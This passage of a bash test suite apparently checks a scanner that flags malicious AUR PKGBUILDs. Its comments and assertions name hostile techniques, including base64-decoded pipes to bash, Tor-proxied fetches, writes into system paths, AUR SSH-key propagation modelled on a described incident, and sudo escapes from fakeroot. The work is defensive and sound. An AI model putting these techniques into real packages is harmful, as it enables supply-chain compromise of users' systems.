# ---------------------------------------------------------------------------
test_pkgbuild_obfuscation() {
    local fixtures="$SCRIPT_DIR/fake_pkgbuilds"
    local base_args=(
        --package-list="$SCRIPT_DIR/fake_package_lists/simple.txt"
        --malicious-npm-list="$SCRIPT_DIR/fake_npm_lists/malicious_npm.txt"
        --check-pkgbuild --no-notify
    )
    local out rc=0

    # Sub-test A: base64 -d | bash → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-base64" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"base64"* ]]; then
        pass "pkgbuild_obfuscation: base64-decode-to-shell detected"
    else
        fail "pkgbuild_obfuscation: base64 pattern missed, rc=$rc"
    fi

    # Sub-test A2: cleanup hint present, exactly once (it's printed once after
    # the whole scan loop, not per-pattern-match or per-file)
    local hint_count
    hint_count=$(grep -c "diff what's flagged above against a fresh clone" <<< "$out") || true
    if [[ "$out" == *"don't delete this cache first"* && "$hint_count" -eq 1 ]]; then
        pass "pkgbuild_obfuscation: cleanup hint present exactly once"
    else
        fail "pkgbuild_obfuscation: cleanup hint missing/duplicated, hint_count=$hint_count, out: $out"
    fi

    # Sub-test A3: `| sha256sum` / `| sha512sum` after `base64 -d` or `tr`
    # must NOT match `| sh` (Patterns 2 and 7). The extension-id idiom
    # (`echo $key | base64 -d | sha256sum | head -c32 | tr 0-9a-f a-p`) is
    # in dozens of browser-extension -bin packages — 33 full-AUR FPs.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-base64-checksum" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" != *"base64-decode-to-shell"* && "$out" != *"rev/tr pipe-to-shell"* ]]; then
        pass "pkgbuild_obfuscation: '| sha256sum' after base64/tr not flagged as '| sh'"
    else
        fail "pkgbuild_obfuscation: sha256sum pipe wrongly matched pipe-to-shell, rc=$rc, out: $out"
    fi

    # Sub-test A4: `base64 -di` (bundled flag), `| env -i bash` (wrapper), a
    # shell name closed by a backtick (`| sh\``), and a decode with an
    # operand + `2>…` between the flag and the pipe are all still caught by
    # Pattern 2 — the pkg-base64 fixture carries one line of each, plus the
    # canonical `base64 -d | bash`, so five base64-decode-to-shell hits.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-base64" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    local b64_hits
    b64_hits=$(grep -c "base64-decode-to-shell" <<< "$out") || true
    if [[ $rc -eq 2 && "$b64_hits" -eq 5 ]]; then
        pass "pkgbuild_obfuscation: bundled flag, wrapper, backtick, and operand+redirect all flagged"
    else
        fail "pkgbuild_obfuscation: a base64-decode-to-shell variant missed, rc=$rc, hits=$b64_hits, out: $out"
    fi

    # Sub-test B: eval $(...) → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-eval" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"eval"* ]]; then
        pass "pkgbuild_obfuscation: eval+subshell detected"
    else
        fail "pkgbuild_obfuscation: eval pattern missed, rc=$rc"
    fi

    # Sub-test C: printf hex → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-printf" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"printf"* ]]; then
        pass "pkgbuild_obfuscation: printf hex/octal detected"
    else
        fail "pkgbuild_obfuscation: printf pattern missed, rc=$rc"
    fi

    # Sub-test C2: octal / leading-zero / quote-split printf obfuscation
    # variants, incl. a quote-split run used as a command with no pipe
    # (code review 2026-08-31) — all four lines must be caught.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-printf-octal" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$(grep -c 'printf hex/octal' <<<"$out")" -eq 4 ]]; then
        pass "pkgbuild_obfuscation: octal/leading-zero/quote-split printf variants detected"
    else
        fail "pkgbuild_obfuscation: printf obfuscation variant missed, rc=$rc, out: $out"
    fi

    # Sub-test D: variable-split reassembly → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-varsplit" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"variable-split"* ]]; then
        pass "pkgbuild_obfuscation: variable-split reassembly detected"
    else
        fail "pkgbuild_obfuscation: varsplit pattern missed, rc=$rc"
    fi

    # Sub-test E: clean PKGBUILD → no WARNING. Regression guards baked into
    # the fixture: a `read -d $'\0'` NUL-delimited find -print0 loop (a lone
    # ANSI-C delimiter byte), and `printf '\033[..m'` / `printf '\x1b[..m'`
    # coloured build output (Pattern 4 must not read ANSI escapes as a
    # byte-by-byte command — 246 packages flagged for this in the full scan).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-clean" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* ]]; then
        pass "pkgbuild_obfuscation: clean PKGBUILD (incl. read -d \$'\\0' idiom) → no false positive"
    else
        fail "pkgbuild_obfuscation: clean PKGBUILD triggered WARNING — false positive, out: $out"
    fi

    # Sub-test G: genuine ANSI-C hex-escape obfuscation (3+ chained \xHH
    # escapes spelling out a command) must still be caught — regression
    # guard so the false-positive fix above didn't just gut the check.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-ansic" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"ANSI-C hex/octal quoting"* ]]; then
        pass "pkgbuild_obfuscation: chained hex-escape obfuscation detected"
    else
        fail "pkgbuild_obfuscation: chained hex-escape obfuscation missed, rc=$rc, out: $out"
    fi

    # Sub-test F: summary table shows the softer "REVIEW" (not "INFECTED") for
    # this check — regression guard for the INFECTED/REVIEW wording split
    # (behavior-based checks like this one are heuristic and false-positive
    # prone, unlike a package-list/hash match, so the summary shouldn't imply
    # the same certainty for both).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-base64" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" --color=never 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"REVIEW"* && "$out" != *"INFECTED"* ]]; then
        pass "pkgbuild_obfuscation: summary shows REVIEW, not INFECTED"
    else
        fail "pkgbuild_obfuscation: expected REVIEW wording in summary, rc=$rc, out: $out"
    fi

    # Sub-tests H/J/K need a real git repo to exercise the git-tracked check
    # (see check_pkgbuild_caches) — can't commit a nested .git into this repo's
    # own fixtures (git would store it as a gitlink, not real files, so it
    # wouldn't survive a fresh clone elsewhere). Build one on the fly instead,
    # reusing the existing static fixture content.
    local gitcfg=(-c user.email=test@test -c user.name=test)

    # Sub-test H: ELF binary sitting directly next to PKGBUILD, committed to
    # the package's own git tree → WARNING + inspect hint
    local elf_git_dir
    elf_git_dir=$(mktemp -d)
    cp -a "$fixtures/pkg-elf/." "$elf_git_dir/"
    git -C "$elf_git_dir" init -q
    git -C "$elf_git_dir" "${gitcfg[@]}" add -A
    git -C "$elf_git_dir" "${gitcfg[@]}" commit -q -m init
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$elf_git_dir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: undocumented ELF binary in"* && \
          "$out" == *"helper-bin"* && \
          "$out" == *"inspect before building"* ]]; then
        pass "pkgbuild_obfuscation: undocumented ELF binary next to PKGBUILD detected"
    else
        fail "pkgbuild_obfuscation: ELF-next-to-PKGBUILD not detected, rc=$rc, out: $out"
    fi
    rm -rf "$elf_git_dir"

    # Sub-test I: ELF binary under src/ (expected build-output location) →
    # NOT flagged — regression guard against false positives on ordinary
    # source downloads/build artifacts. No git needed: excluded structurally
    # by -maxdepth 1 before the git-tracked check ever runs.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-elf-buildoutput" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* && "$out" != *"ELF"* ]]; then
        pass "pkgbuild_obfuscation: ELF under src/ not flagged"
    else
        fail "pkgbuild_obfuscation: ELF under src/ incorrectly flagged, rc=$rc, out: $out"
    fi

    # Sub-test J: symlink (not a plain file) committed to git next to
    # PKGBUILD, pointing at an ELF binary → still WARNING. Regression guard
    # for a real gap found in code review: plain `find -type f` excludes
    # symlinks (type l), so a symlinked ELF evaded Sub-test H's detection
    # entirely until `find -L` was added.
    local symlink_git_dir
    symlink_git_dir=$(mktemp -d)
    cp -a "$fixtures/pkg-elf-symlink/." "$symlink_git_dir/"
    git -C "$symlink_git_dir" init -q
    git -C "$symlink_git_dir" "${gitcfg[@]}" add -A
    git -C "$symlink_git_dir" "${gitcfg[@]}" commit -q -m init
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$symlink_git_dir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: undocumented ELF binary in"* && "$out" == *"helper-bin"* ]]; then
        pass "pkgbuild_obfuscation: symlinked ELF binary next to PKGBUILD detected"
    else
        fail "pkgbuild_obfuscation: symlinked ELF binary not detected, rc=$rc, out: $out"
    fi
    rm -rf "$symlink_git_dir"

    # Sub-test K: ELF binary present next to PKGBUILD but NOT committed to
    # git (only PKGBUILD/.SRCINFO tracked) → NOT flagged. Regression guard
    # for a real false positive reported live on pistol-bin/coolercontrol-bin:
    # both are legitimate -bin packages whose source_$CARCH=() is a raw
    # binary URL — makepkg downloads it straight into this same top-level
    # dir as a normal part of building (confirmed by reproducing an actual
    # `yay`-style build of pistol-bin: `git status` shows the binary as `??`,
    # untracked), completely unrelated to what the maintainer committed.
    local untracked_git_dir
    untracked_git_dir=$(mktemp -d)
    cp -a "$fixtures/pkg-elf/PKGBUILD" "$untracked_git_dir/"
    git -C "$untracked_git_dir" init -q
    git -C "$untracked_git_dir" "${gitcfg[@]}" add PKGBUILD
    git -C "$untracked_git_dir" "${gitcfg[@]}" commit -q -m init
    cp -a "$fixtures/pkg-elf/helper-bin" "$untracked_git_dir/"
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$untracked_git_dir" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* && "$out" != *"ELF"* ]]; then
        pass "pkgbuild_obfuscation: untracked ELF (makepkg source download, not committed) not flagged"
    else
        fail "pkgbuild_obfuscation: untracked ELF incorrectly flagged, rc=$rc, out: $out"
    fi
    rm -rf "$untracked_git_dir"

    # Sub-test L: duplicate source=() declaration → WARNING. Reported live:
    # storageexplorer-bin prepended a fake source=('optimizer') above the
    # real source=() array, staging a git-tracked binary makepkg never
    # actually references since the real array silently wins.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-dupsource" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: duplicate source=() declaration in"* ]]; then
        pass "pkgbuild_obfuscation: duplicate source=() declaration detected"
    else
        fail "pkgbuild_obfuscation: duplicate source=() not detected, rc=$rc, out: $out"
    fi

    # Sub-test M: source=() plus per-arch source_x86_64=()/source_i686=() →
    # NOT flagged. Regression guard against false positives on the normal,
    # widely-used multi-arch PKGBUILD idiom — each key is tracked separately,
    # so distinct keys appearing once each must not look like a duplicate.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-multiarch" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* && "$out" != *"duplicate"* ]]; then
        pass "pkgbuild_obfuscation: per-arch source_\$CARCH=() not flagged as duplicate"
    else
        fail "pkgbuild_obfuscation: per-arch source_\$CARCH=() incorrectly flagged, rc=$rc, out: $out"
    fi

    # Sub-test N: source=() followed by source+=(...) (idiomatic array
    # append) -> NOT flagged. Regression guard for a real false positive
    # reported live on vscodium-bin: its PKGBUILD declares source=(...) then
    # appends one more entry via source+=("...code.svg"), which the
    # duplicate-source regex used to conflate with a second cold source=()
    # declaration since its capture group didn't distinguish "=" from "+=".
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-source-append" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"WARNING"* && "$out" != *"duplicate"* ]]; then
        pass "pkgbuild_obfuscation: source=() then source+=() append not flagged as duplicate"
    else
        fail "pkgbuild_obfuscation: source=() then source+=() append incorrectly flagged, rc=$rc, out: $out"
    fi

    # Sub-test O: source+=('optimizer') staged BEFORE the real source=(...)
    # -> WARNING. Regression guard for the storageexplorer-bin attack with
    # the two operators swapped: source+=(...) on an as-yet-unset array is
    # bash-equivalent to source=(...), so a fake entry staged via += before
    # a later bare source=() is silently discarded exactly like the
    # already-caught two-bare-= case (Sub-test L) -- the Sub-test N fix must
    # not blind the check to this ordering just because a `+=` is involved.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-source-append-before-dup" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: duplicate source=() declaration in"* ]]; then
        pass "pkgbuild_obfuscation: source+=() staged before real source=() detected as duplicate"
    else
        fail "pkgbuild_obfuscation: source+=() staged before real source=() not detected, rc=$rc, out: $out"
    fi

    # Sub-tests P-S: patterns added after the 2026-08-23 xsnow/xsnow-bin
    # AUR incident (aur-general mailing list) — a .install scriptlet pulled
    # a payload binary through Tor into /usr/local/bin, then self-propagated
    # by harvesting local SSH keys and pushing a trojaned install= field
    # into every other AUR repo reachable with them. Fixtures below use the
    # actual technique from the real .xsnow.install, not a paraphrase.

    # Sub-test P: curl through a SOCKS/Tor proxy to an .onion address → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-tor-fetch" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: Tor/SOCKS-proxied fetch in"* ]]; then
        pass "pkgbuild_obfuscation: Tor/SOCKS-proxied fetch detected"
    else
        fail "pkgbuild_obfuscation: Tor/SOCKS-proxied fetch not detected, rc=$rc, out: $out"
    fi

    # Sub-test Q: download written straight into /usr/local/bin (not the
    # makepkg sandbox) → WARNING. Regression guard: a clean PKGBUILD fetching
    # its own source into $srcdir must NOT trip this (checked via pkg-clean
    # in Sub-test E already using a plain source=() URL, no -o at all).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-dl-syspath" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: download targets a system path"* ]]; then
        pass "pkgbuild_obfuscation: download-to-system-path detected"
    else
        fail "pkgbuild_obfuscation: download-to-system-path not detected, rc=$rc, out: $out"
    fi

    # Sub-test R: reference to the AUR's own git SSH remote → WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-aur-ssh" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: reference to the AUR git SSH remote in"* ]]; then
        pass "pkgbuild_obfuscation: AUR git SSH remote reference detected"
    else
        fail "pkgbuild_obfuscation: AUR git SSH remote reference not detected, rc=$rc, out: $out"
    fi

    # Sub-test R2: a commented "# push to ssh://aur@aur.archlinux.org/..." note
    # must NOT flag — standard maintainer boilerplate, 21 packages in the
    # full-AUR scan carry it. Pattern 12 skips comments (like 13/14/15).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-aur-ssh-comment" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" == *"Clean"* && "$out" != *"AUR git SSH remote"* ]]; then
        pass "pkgbuild_obfuscation: commented AUR SSH remote note not flagged"
    else
        fail "pkgbuild_obfuscation: commented AUR SSH remote note wrongly flagged, rc=$rc, out: $out"
    fi

    # Sub-test S: pacman -S --noconfirm invoked from a scriptlet → WARNING.
    # Regression guard: a read-only pacman query (e.g. -Qi, as archcanary's
    # own PKGBUILD post_install does to check whether lynis is installed)
    # must NOT trip this — no --noconfirm on that line, covered by pkg-clean
    # staying clean in Sub-test E.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-pacman-noninteractive" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: non-interactive pacman call in"* ]]; then
        pass "pkgbuild_obfuscation: non-interactive pacman call detected"
    else
        fail "pkgbuild_obfuscation: non-interactive pacman call not detected, rc=$rc, out: $out"
    fi

    # Sub-test T: a single scriptlet combining all four techniques (same
    # shape as the real .xsnow.install, values defanged/synthetic — not the
    # verbatim incident payload, deliberately not committing a working
    # backdoor script into the repo) → all four new patterns fire on one
    # file. Belt-and-suspenders: any one pattern alone already flags it, but
    # this guards against a future edit narrowing a regex enough to lose
    # coverage on the combined real-world shape.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-multi-technique" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"Tor/SOCKS-proxied fetch"* \
          && "$out" == *"download targets a system path"* \
          && "$out" == *"reference to the AUR git SSH remote"* \
          && "$out" == *"non-interactive pacman call"* ]]; then
        pass "pkgbuild_obfuscation: combined multi-technique payload caught by all 4 new patterns"
    else
        fail "pkgbuild_obfuscation: combined multi-technique payload not fully caught, rc=$rc, out: $out"
    fi

    # Sub-tests U-V: regression guards for two evasions of Sub-test P found in
    # code review, both confirmed live before the fix — the original re_tor_proxy/
    # re_dl_syspath required "-x"/"-o" as a standalone flag, so curl's extremely
    # common bundled short-option style (-fsSLx, -fsSLo) evaded both patterns
    # entirely; re_onion required a delimiter right after ".onion", so a bare
    # .onion URL as the last token on a line evaded it too.

    # Sub-test U: bundled curl flags (-fsSLx proxy ... ) → still WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-tor-fetch-bundled" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: Tor/SOCKS-proxied fetch in"* ]]; then
        pass "pkgbuild_obfuscation: bundled curl short-flags (-fsSLx) still detected"
    else
        fail "pkgbuild_obfuscation: bundled curl short-flags (-fsSLx) evaded detection, rc=$rc, out: $out"
    fi

    # Sub-test V: bare .onion URL at end-of-line (no trailing delimiter) → still WARNING
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-onion-eol" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: Tor/SOCKS-proxied fetch in"* ]]; then
        pass "pkgbuild_obfuscation: bare .onion URL at end-of-line still detected"
    else
        fail "pkgbuild_obfuscation: bare .onion URL at end-of-line evaded detection, rc=$rc, out: $out"
    fi

    # Sub-test W: Pattern 13's comment exemption. A commented-out `# sudo
    # pacman -U --noconfirm ./...` build reminder must NOT be flagged
    # (regression for the EndeavourOS forum false positive against
    # timeshift's archlinux/PKGBUILD) — but the exemption is Pattern 13
    # only: a commented Tor/onion fetch in the same fixture must STILL be
    # flagged, so a payload staged in a comment stays visible.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-commented-out" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" != *"non-interactive pacman call"* \
          && "$out" == *"WARNING: Tor/SOCKS-proxied fetch in"* ]]; then
        pass "pkgbuild_obfuscation: commented pacman reminder exempt, commented Tor fetch still flagged"
    else
        fail "pkgbuild_obfuscation: comment handling wrong, rc=$rc, out: $out"
    fi

    # Sub-test X: sudo in a PKGBUILD build function → WARNING. From a full-AUR
    # static-rules scan (Andreas Reichel, 2026-08-25): tarah's package() runs
    # `sudo cp target/release/tarah /usr/bin`, past fakeroot onto the system.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: privilege escalation (sudo/doas/pkexec) in"* ]]; then
        pass "pkgbuild_obfuscation: sudo in PKGBUILD detected"
    else
        fail "pkgbuild_obfuscation: sudo in PKGBUILD not detected, rc=$rc, out: $out"
    fi

    # Sub-test X2: Pattern 14 false-positive surface — `sudo` as instruction
    # text (echo/printf/heredoc/comment) in build(), and `sudo -u <user>`
    # (run a step AS another user, not a fakeroot escape), must NOT flag.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-fp" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"privilege escalation"* ]]; then
        pass "pkgbuild_obfuscation: instruction-text sudo and 'sudo -u' not flagged"
    else
        fail "pkgbuild_obfuscation: Pattern 14 FP-surface case wrongly flagged, rc=$rc, out: $out"
    fi

    # Sub-test X3: Pattern 14 is PKGBUILD-only — a .install scriptlet already
    # runs as root, so `sudo systemctl enable` there is a common packaging
    # mistake, not a fakeroot escape (full-AUR scan: ~250 such packages).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-install" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ "$out" != *"privilege escalation"* ]]; then
        pass "pkgbuild_obfuscation: sudo in a .install scriptlet not flagged (PKGBUILD-only)"
    else
        fail "pkgbuild_obfuscation: .install sudo wrongly flagged, rc=$rc, out: $out"
    fi

    # Sub-test X4: `sudo -u root` / `-u 0` is not de-escalation — it runs as
    # root, the escape Pattern 14 targets. The `sudo -u <user>` carve-out
    # must not swallow it (evasion guard, incl. a quoted `-u "root"`).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-runas-root" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: privilege escalation (sudo/doas/pkexec) in"* ]]; then
        pass "pkgbuild_obfuscation: sudo -u root still flagged (not de-escalation)"
    else
        fail "pkgbuild_obfuscation: sudo -u root evaded Pattern 14, rc=$rc, out: $out"
    fi

    # Sub-test X5: a decoy `sudo -u nobody` earlier on a compound line must
    # not shield a real `; sudo cp` later on it — Pattern 14 splits the line
    # into commands and judges each.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-decoy" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: privilege escalation (sudo/doas/pkexec) in"* ]]; then
        pass "pkgbuild_obfuscation: decoy 'sudo -u' does not shield a later 'sudo cp' on the same line"
    else
        fail "pkgbuild_obfuscation: compound-line decoy evaded Pattern 14, rc=$rc, out: $out"
    fi

    # Sub-test X7: a quoted sole argument (`sudo "$srcdir/linter"`, fsearch-bin)
    # must not vanish with the quote-stripping and dodge Pattern 14.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-quoted" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: privilege escalation (sudo/doas/pkexec) in"* ]]; then
        pass "pkgbuild_obfuscation: quoted sole argument to sudo flagged"
    else
        fail "pkgbuild_obfuscation: quoted-argument sudo evaded Pattern 14, rc=$rc, out: $out"
    fi

    # Sub-test X6: `sudo tar -u` — `-u` is tar's flag, not sudo's option, so
    # this is a real escape. The run-as carve-out must only fire when `-u` is
    # sudo's own option.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-priv-esc-tar-u" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: privilege escalation (sudo/doas/pkexec) in"* ]]; then
        pass "pkgbuild_obfuscation: 'sudo tar -u' flagged (-u is not sudo's option here)"
    else
        fail "pkgbuild_obfuscation: 'sudo tar -u' evaded Pattern 14, rc=$rc, out: $out"
    fi

    # Sub-test Y: an unchecksummed MR/PR patch diff URL → WARNING. Same scan:
    # freetype2-wps pulls its patch from a live GitLab MR diff, sha256=SKIP.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"WARNING: source/patch from a mutable merge-request/pull-request URL in"* ]]; then
        pass "pkgbuild_obfuscation: unchecksummed mutable MR/PR patch URL detected"
    else
        fail "pkgbuild_obfuscation: mutable MR/PR patch URL not detected, rc=$rc, out: $out"
    fi

    # Sub-test Y2: an MR/PR URL that appears only in a *comment* (provenance
    # note for a vendored patch) must NOT be flagged.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch-comment" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"mutable merge-request"* ]]; then
        pass "pkgbuild_obfuscation: MR/PR URL in a comment not flagged"
    else
        fail "pkgbuild_obfuscation: commented MR/PR URL wrongly flagged, rc=$rc, out: $out"
    fi

    # Sub-test Y3: the calibration fix — an MR/PR patch URL WITH a real
    # sha256sum is pinned (makepkg verification fails loudly on a force-push)
    # → NOT flagged. 154 of 249 full-AUR hits were pinned like this.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch-pinned" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"mutable merge-request"* ]]; then
        pass "pkgbuild_obfuscation: checksum-pinned MR/PR patch not flagged"
    else
        fail "pkgbuild_obfuscation: pinned MR/PR patch wrongly flagged, rc=$rc, out: $out"
    fi

    # Sub-test Y4: positional pairing — a real hash on one entry does not pin
    # a SKIP MR-patch entry at another index → still flagged.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch-mixed" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 && "$out" == *"mutable merge-request"* ]]; then
        pass "pkgbuild_obfuscation: MR/PR patch flagged despite a real hash on another entry"
    else
        fail "pkgbuild_obfuscation: positional check missed the mixed case, rc=$rc, out: $out"
    fi

    # Sub-test Y5: a real hash in a SECOND integrity array (md5sums=SKIP,
    # sha256sums=real) pins the entry → NOT flagged.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch-multisums" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"mutable merge-request"* ]]; then
        pass "pkgbuild_obfuscation: MR/PR patch pinned via a second integrity array not flagged"
    else
        fail "pkgbuild_obfuscation: second-array hash not honoured, rc=$rc, out: $out"
    fi

    # Sub-test Y6: an MR/PR patch added via source+=() and pinned via
    # sha256sums+=() — makepkg concatenates the += arrays, so it is pinned
    # and must NOT be flagged (the array parser accumulates += continuations).
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-mutable-patch-append" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 0 && "$out" != *"mutable merge-request"* ]]; then
        pass "pkgbuild_obfuscation: source+=() MR patch pinned via sha256sums+=() not flagged"
    else
        fail "pkgbuild_obfuscation: source+=() checksum not honoured, rc=$rc, out: $out"
    fi

    # Sub-test Z1: Pattern 16 — a Cyrillic letter in the url= host and a
    # Greek letter in the host of a *multi-line* source=() URL entry (on a
    # continuation line, not the `source=(` line) → WARNING. Regression
    # guard for the array-parse path.
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-unicode-homograph" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 \
          && "$out" == *"WARNING: deceptive character in a url=/source= host in"* \
          && "$out" == *"url= https"* && "$out" == *"source: foo-"* ]]; then
        pass "pkgbuild_obfuscation: look-alike letter in url= and a multi-line source=() URL host detected"
    else
        fail "pkgbuild_obfuscation: homograph url/source not detected, rc=$rc, out: $out"
    fi

    # Sub-test Z2: Pattern 16 — a bidi override in the url= host and a
    # zero-width space hidden in a source=() URL host → WARNING, with the
    # offending bytes rendered visibly ($'\NNN').
    rc=0
    out=$(PKGBUILD_CACHE_DIRS="$fixtures/pkg-unicode-hidden" \
        "$REPO_DIR/archcanary.sh" "${base_args[@]}" 2>&1) || rc=$?
    if [[ $rc -eq 2 \
